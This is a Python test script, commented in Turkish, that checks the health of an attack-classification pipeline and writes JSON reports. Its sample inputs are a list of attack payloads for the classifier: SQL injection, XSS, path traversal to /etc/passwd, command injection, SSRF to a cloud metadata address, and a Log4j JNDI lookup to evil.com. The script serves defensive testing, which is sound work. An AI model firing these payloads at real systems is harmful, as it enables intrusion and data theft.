#!/usr/bin/env python3
# test_system_health.py - Sistem Sağlık Testi (GERÇEK HATA RAPORLAMA)
import sys
import os
import json
import time
import importlib
from datetime import datetime
from typing import Dict, List

sys.stdout.reconfigure(encoding='utf-8', errors='replace')
sys.stderr.reconfigure(encoding='utf-8', errors='replace')
sys.path.insert(0, 'modules')

SAMPLE_TEXTS = {
    "sql_injection": "admin' OR '1'='1' -- SQL injection test",
    "xss": "<script>alert('XSS')</script> test",
    "path_traversal": "../../../../etc/passwd test",
    "command_injection": "127.0.0.1; whoami test",
    "ssrf": "http://169.254.169.254/latest/meta-data/ test",
    "log4j": "${jndi:ldap://evil.com/a} test",
    "auth_bypass": "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
    "blind_sqli": "id=5' AND SLEEP(5)-- test",
    "dom_xss": "<iframe src=\"javascript:alert(1)\"></iframe> test"
}

class SystemHealthTester:
    def __init__(self):
        self.results = {
            "imports": {},
            "functions": {},
            "pipeline": {},
            "data_integrity": {},
            "ontology": {},
            "plugins": {},
            "errors": [],
            "warnings": []
        }
        self.pipeline = None
        self.start_time = time.time()
    
    def run(self):
        print("=" * 80)
        print("SİSTEM SAĞLIK TESTİ (GERÇEK HATA RAPORLAMA)")
        print("=" * 80)
        
        self.test_imports()
        self.test_functions()
        self.test_pipeline_execution()
        self.test_data_integrity()
        self.test_ontology()
        self.test_plugins()
        self.generate_reports()
        self._print_summary()
        
        print(f"\n✅ Test tamamlandı. Süre: {time.time() - self.start_time:.2f}s")
    
    def test_imports(self):
        print("\n[1] IMPORT TESTİ...")
        modules = ["pipeline_plugin", "validator", "ai_review", "graph_builder", 
                  "context_analyzer", "signal_reducer", "attack_classifier",
                  "quality_scorer", "reasoning_scorer", "primary_selector"]
        
        for mod in modules:
            try:
                importlib.import_module(mod)
                self.results["imports"][mod] = {"status": "✅"}
                print(f"  ✅ {mod}")
            except Exception as e:
                self.results["imports"][mod] = {"status": "❌", "error": str(e)}
                self.results["errors"].append(f"Import: {mod} - {e}")
                print(f"  ❌ {mod}")
    
    def test_functions(self):
        print("\n[2] FONKSİYON TESTİ...")
        test_cases = [
            ("pipeline_plugin", "PluginPipeline", "process_text"),
            ("validator", "Validator", "validate"),
            ("ai_review", "AIReview", "review"),
            ("graph_builder", "GraphBuilder", "build_graph"),
            ("context_analyzer", "ContextAnalyzer", "analyze"),
            ("signal_reducer", "SignalReducer", "get_attack_classes"),
            ("attack_classifier", "AttackClassifier", "classify"),
            ("quality_scorer", "QualityScorer", "calculate"),
            ("reasoning_scorer", "ReasoningScorer", "calculate"),
            ("primary_selector", "PrimarySelector", "select")
        ]
        
        for mod_name, class_name, method_name in test_cases:
            key = f"{mod_name}.{class_name}.{method_name}"
            try:
                module = importlib.import_module(mod_name)
                if hasattr(module, class_name):
                    cls = getattr(module, class_name)
                    if hasattr(cls, method_name):
                        self.results["functions"][key] = {"status": "✅"}
                        print(f"  ✅ {key}")
                    else:
                        self.results["functions"][key] = {"status": "❌"}
                        self.results["errors"].append(f"Metod yok: {key}")
                        print(f"  ❌ {key}")
                else:
                    self.results["functions"][key] = {"status": "❌"}
                    self.results["errors"].append(f"Sınıf yok: {mod_name}.{class_name}")
                    print(f"  ❌ {key}")
            except Exception as e:
                self.results["functions"][key] = {"status": "❌", "error": str(e)}
                self.results["errors"].append(f"Fonksiyon: {key} - {e}")
                print(f"  ❌ {key}")
    
    def test_pipeline_execution(self):
        print("\n[3] PIPELINE ÇALIŞTIRMA TESTİ...")
        
        try:
            from modules.pipeline_plugin import PluginPipeline
            self.pipeline = PluginPipeline(data_dir="data", use_ai=False)
            self.results["pipeline"]["init"] = {"status": "✅"}
            print("  ✅ Pipeline başlatıldı")
            
            for name, text in SAMPLE_TEXTS.items():
                try:
                    result = self.pipeline.process_text(text, "auto")
                    
                    # GERÇEK KONTROL - Unknown ise FAIL
                    if not result:
                        self.results["pipeline"][name] = {"status": "❌", "error": "Sonuç yok"}
                        self.results["errors"].append(f"Pipeline: {name} - sonuç yok")
                        print(f"  ❌ {name}: SONUÇ YOK")
                        continue
                    
                    primary = result.get("primary_attack", "Unknown")
                    classes = result.get("attack_classes", [])
                    
                    # EĞER PRIMARY UNKNOWN İSE HATA
                    if primary == "Unknown" or not classes:
                        self.results["pipeline"][name] = {
                            "status": "❌",
                            "error": f"Primary=Unknown veya classes=[]",
                            "primary": primary,
                            "classes": classes
                        }
                        self.results["errors"].append(f"Pipeline: {name} - Unknown çıktı")
                        print(f"  ❌ {name}: Unknown (classes: {classes})")
                    else:
                        self.results["pipeline"][name] = {
                            "status": "✅",
                            "primary": primary,
                            "classes": classes
                        }
                        print(f"  ✅ {name}: {primary} ({len(classes)} attack)")
                        
                except Exception as e:
                    self.results["pipeline"][name] = {"status": "❌", "error": str(e)}
                    self.results["errors"].append(f"Pipeline: {name} - {str(e)[:50]}")
                    print(f"  ❌ {name}: {str(e)[:50]}")
                    
        except Exception as e:
            self.results["pipeline"]["init"] = {"status": "❌", "error": str(e)}
            self.results["errors"].append(f"Pipeline init: {e}")
            print(f"  ❌ Pipeline başlatılamadı: {e}")
    
    def test_data_integrity(self):
        print("\n[4] VERİ BÜTÜNLÜĞÜ TESTİ...")
        
        if not self.pipeline:
            print("  ⚠️ Pipeline yok, test atlanıyor")
            return
        
        try:
            result = self.pipeline.process_text("admin' OR '1'='1' -- test", "auto")
            if not result:
                self.results["data_integrity"] = {"status": "❌", "error": "Sonuç yok"}
                print("  ❌ Veri bütünlüğü: Sonuç yok")
                return
            
            # GERÇEK KONTROL
            checks = {
                "attack_classes": bool(result.get("attack_classes")),
                "primary_attack": result.get("primary_attack") != "Unknown",
                "graph": bool(result.get("graph", {}).get("nodes"))
            }
            
            all_ok = all(checks.values())
            status = "✅" if all_ok else "❌"
            
            if not all_ok:
                missing = [k for k, v in checks.items() if not v]
                self.results["errors"].append(f"Veri bütünlüğü: eksik {missing}")
            
            self.results["data_integrity"] = {
                "status": status,
                "checks": checks
            }
            print(f"  ✅ Veri bütünlüğü: {status}")
            
        except Exception as e:
            self.results["data_integrity"] = {"status": "❌", "error": str(e)}
            self.results["errors"].append(f"Veri bütünlüğü: {e}")
            print(f"  ❌ Veri bütünlüğü hatası: {e}")
    
    def test_ontology(self):
        print("\n[5] ONTOLOJİ TESTİ...")
        try:
            with open("data/ontology.json", "r", encoding="utf-8") as f:
                ontology = json.load(f)
            attack_classes = ontology.get("attack_classes", {})
            self.results["ontology"] = {
                "status": "✅",
                "attack_count": len(attack_classes)
            }
            print(f"  ✅ Ontoloji: {len(attack_classes)} attack")
        except Exception as e:
            self.results["ontology"] = {"status": "❌", "error": str(e)}
            self.results["errors"].append(f"Ontoloji: {e}")
            print(f"  ❌ Ontoloji hatası: {e}")
    
    def test_plugins(self):
        print("\n[6] PLUGIN TESTİ...")
        try:
            from modules.signal_manager import SignalManager
            sm = SignalManager(data_dir="data")
            self.results["plugins"] = {
                "status": "✅",
                "count": len(sm.plugins),
                "ids": list(sm.plugins.keys())
            }
            print(f"  ✅ {len(sm.plugins)} plugin yüklendi")
        except Exception as e:
            self.results["plugins"] = {"status": "❌", "error": str(e)}
            self.results["errors"].append(f"Plugin: {e}")
            print(f"  ❌ Plugin hatası: {e}")
    
    def generate_reports(self):
        os.makedirs("test_reports", exist_ok=True)
        
        # Rapor 1: Genel
        with open("test_reports/01_genel_rapor.json", "w", encoding="utf-8") as f:
            json.dump({
                "timestamp": datetime.now().isoformat(),
                "imports": self.results["imports"],
                "functions": self.results["functions"],
                "errors": self.results["errors"]
            }, f, ensure_ascii=False, indent=2)
        print("  ✅ Rapor 1: 01_genel_rapor.json")
        
        # Rapor 2: Özet
        with open("test_reports/02_kisa_ozet.json", "w", encoding="utf-8") as f:
            json.dump({
                "timestamp": datetime.now().isoformat(),
                "status": "✅" if len(self.results["errors"]) == 0 else "❌",
                "imports": f"{sum(1 for v in self.results['imports'].values() if v.get('status')=='✅')}/{len(self.results['imports'])}",
                "functions": f"{sum(1 for v in self.results['functions'].values() if v.get('status')=='✅')}/{len(self.results['functions'])}",
                "pipeline": f"{sum(1 for k,v in self.results['pipeline'].items() if k!='init' and v.get('status')=='✅')}/{len(self.results['pipeline'])-1}",
                "plugins": self.results["plugins"].get("count", 0),
                "errors": len(self.results["errors"])
            }, f, ensure_ascii=False, indent=2)
        print("  ✅ Rapor 2: 02_kisa_ozet.json")
        
        # Rapor 3: Hatalar
        with open("test_reports/03_hatalar.json", "w", encoding="utf-8") as f:
            json.dump({
                "timestamp": datetime.now().isoformat(),
                "errors": self.results["errors"],
                "pipeline_failures": [k for k,v in self.results["pipeline"].items() if k!="init" and v.get("status")=="❌"]
            }, f, ensure_ascii=False, indent=2)
        print("  ✅ Rapor 3: 03_hatalar.json")
        
        # Rapor 4: Veri Bütünlüğü
        with open("test_reports/04_veri_butunlugu.json", "w", encoding="utf-8") as f:
            json.dump({
                "timestamp": datetime.now().isoformat(),
                "data_integrity": self.results["data_integrity"],
                "ontology": self.results["ontology"],
                "plugins": self.results["plugins"]
            }, f, ensure_ascii=False, indent=2)
        print("  ✅ Rapor 4: 04_veri_butunlugu.json")
        
        # Rapor 5: Pipeline
        with open("test_reports/05_pipeline_sonuclari.json", "w", encoding="utf-8") as f:
            pipeline_results = {k:v for k,v in self.results["pipeline"].items() if k!="init"}
            json.dump({
                "timestamp": datetime.now().isoformat(),
                "pipeline_results": pipeline_results
            }, f, ensure_ascii=False, indent=2)
        print("  ✅ Rapor 5: 05_pipeline_sonuclari.json")
    
    def _print_summary(self):
        print("\n" + "=" * 60)
        print("TEST ÖZETİ")
        print("=" * 60)
        
        pipeline_ok = sum(1 for k,v in self.results["pipeline"].items() if k!="init" and v.get("status")=="✅")
        pipeline_total = len(self.results["pipeline"]) - 1
        
        print(f"Import: {sum(1 for v in self.results['imports'].values() if v.get('status')=='✅')}/{len(self.results['imports'])}")
        print(f"Fonksiyon: {sum(1 for v in self.results['functions'].values() if v.get('status')=='✅')}/{len(self.results['functions'])}")
        print(f"Pipeline: {pipeline_ok}/{pipeline_total}")
        print(f"Hata: {len(self.results['errors'])}")
        print(f"Plugin: {self.results['plugins'].get('count', 0)}")
        
        if self.results["errors"]:
            print("\n❌ İLK 5 HATA:")
            for err in self.results["errors"][:5]:
                print(f"  - {err}")
        
        print("=" * 60)

if __name__ == "__main__":
    tester = SystemHealthTester()
    tester.run()
